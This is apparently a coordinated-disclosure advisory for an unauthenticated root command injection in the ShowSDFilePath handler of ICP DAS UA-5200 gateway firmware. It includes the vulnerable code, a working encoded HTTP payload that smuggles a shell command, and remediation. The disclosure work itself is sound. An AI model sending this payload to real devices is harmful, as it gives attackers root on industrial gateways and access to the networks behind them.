# [CVE-TBD] ICP DAS UA-5200 1.4.6.0 Unauthenticated OS Command Injection in ShowSDFilePath Handler

## VulDB Submission Fields

- Vendor: ICP DAS
- Product: UA-5200
- Version or Commit: 1.4.6.0
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: https://github.com/Zimo-666/cves/tree/main/icpdas-ua-5200/02-showsdfilepath-command-injection
- Description:

```
The ShowSDFilePath CGI handler of ICP DAS UA-5200 firmware v1.4.6.0 (UA-5231, OS image build 2025-06-27, tested) builds the path FilePath = "/mnt/SD" + Parameter[0] and passes the unquoted string "ls -lht " + FilePath + " | awk ..." to child_process.execSync three times in /app/Web/Server/ArmAngstromInstructionSet.js. A semicolon in the first ParameterArray element terminates the ls command, and a trailing # comments out the fixed awk pipeline, so the attacker can execute an arbitrary shell command. The /CGI endpoint performs no authentication and the Node.js service runs as root. Reproduction: GET /CGI?RestApi=ShowSDFilePath&ParameterArray=%2F%3Bid%3E%2Fdev%2Fshm%2Fpoc%3B%23 returns [["total 0",""],["total 0",""],["total 0",""]], then GET /DownloadFile/poc returns "uid=0(root) gid=0(root) groups=0(root)". The same command table is also reachable through the unauthenticated Socket.IO ShowSDFilePath event. The identical handler is present in the vendor's current v1.5.6.5 package (application files dated 2026-06-10), where the same request also executes id as root. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

### Summary

The SD-card file browser uses the SDK's file listing helper `ShowSDFilePath`. The handler prefixes the request parameter with the fixed mount point `/mnt/SD` and passes the concatenated path to `ls -lht ... | awk ...` through `execSync`. The parameter is not quoted and not validated, so shell metacharacters are interpreted. The `#` character is accepted in the query string and can be used to comment out the fixed `awk` pipeline, which makes the injected command execute cleanly.

### Affected Product and Firmware

- Vendor: ICP DAS Co., Ltd.
- Product: UA-5200 series IIoT edge gateway (the tested unit reports UA-5231)
- Firmware: OS image v1.4.6.0, build date 2025-06-27, SHA-256 `8168db265090cd5e2a2fff0ffb8295c6e632ac15362b57b30d6f3bae158347d4`
- The handler is implemented in `/app/Web/Server/ArmAngstromInstructionSet.js`.
- The vendor's current release is v1.5.6.5 (2026-06-30). The same vulnerable handler body is present in that package (application files dated 2026-06-10, package SHA-256 `6dd62463e43994a9f83a224f5949239c16615465fe7de302c14c4cefc04cca35`), and the PoC was reproduced with that package's web application code.

### Vulnerability Details and Root Cause

```js
// /app/Web/Server/ArmAngstromInstructionSet.js
ArmAngstromInstructionSet.prototype._ShowSDFilePath_ = function (Parameter) {
  var Return = new Array(), execSync = require('child_process').execSync, fs = require("fs");
  try {
    var FilePath = "/mnt/SD" + Parameter[0];
    var FileName = execSync("ls -lht " + FilePath + " | awk '{print $9}'");
    var FileType = execSync("ls -lht " + FilePath + " | awk '{print $1}'");
    var FileSize = execSync("ls -lht " + FilePath + " | awk '{print $5}'");
    ...
```

`Parameter[0]` is concatenated into a shell command line without quoting. The handler's error branch even returns the failed command line to the client, which confirms the construction. The `/CGI` route has no authentication, and the Node.js application runs as root.

### Vulnerable Component / Function / Call Chain

```
HTTP GET /CGI?RestApi=ShowSDFilePath&ParameterArray=<payload>
  -> app.js: app.get('/CGI', ...)                          (no authentication)
  -> CommandFunction["ShowSDFilePath"](ParameterArray)
  -> ArmAngstromInstructionSet._ShowSDFilePath_(Parameter)
  -> child_process.execSync('ls -lht /mnt/SD' + Parameter[0] + ' | awk ...')
  -> /bin/sh -c  ->  ';' + '#'  ->  arbitrary command as root
```

The same handler is also bound to the Socket.IO event `ShowSDFilePath`.

### Authentication Requirements and Attack Conditions

- No authentication is required on `/CGI`.
- The device's HTTP management port must be reachable.
- The SD-card mount does not need to exist; the injected command runs before `ls` output matters.

### Proof of Concept and Reproduction

Step 1:

```
GET /CGI?RestApi=ShowSDFilePath&ParameterArray=%2F%3Bid%3E%2Fdev%2Fshm%2Fpoc%3B%23 HTTP/1.1
Host: <host>
Connection: close
```

Expected response: `[["total 0",""],["total 0",""],["total 0",""]]` (the array shape depends on the SD contents).

Step 2:

```
GET /DownloadFile/poc HTTP/1.1
Host: <host>
Connection: close
```

Expected response body: `uid=0(root) gid=0(root) groups=0(root)`.

Normal-input control: `GET /CGI?RestApi=ShowSDFilePath&ParameterArray=%2F` returns only directory entries and does not create the file.

### Observed Results and Evidence

In an isolated rehosting of the vendor OS image, Step 1 returned the array shown above and Step 2 returned exactly `uid=0(root) gid=0(root) groups=0(root)`. No authentication header or cookie was sent.

### Security Impact

Unauthenticated root command execution. The device's industrial runtime, configuration, certificates and project data are exposed to the attacker, and the gateway can be used to reach the downstream industrial network.

### CWE and CVSS Vector

- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
- CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8)

### Related CVEs / Novelty Analysis

CVE-2026-84059 covers command injection in the `SetHostname` handler. This report is a separate handler (`ShowSDFilePath`), a separate command construction and a separate sink. No public advisory or code reference for this handler was found in CVE/NVD records or public code search.

### Suggested Remediation

- Do not build a shell command from request data. Use `fs.readdir`/`fs.stat` to list the directory, or invoke `ls` with `execFile` and an argument array.
- Require authentication on `/CGI` and Socket.IO command events.
- Run the web service as an unprivileged user.

### Disclosure Status

Reported to the vendor through the coordinated disclosure process; CVE ID requested (CVE-TBD). This directory is the public advisory.
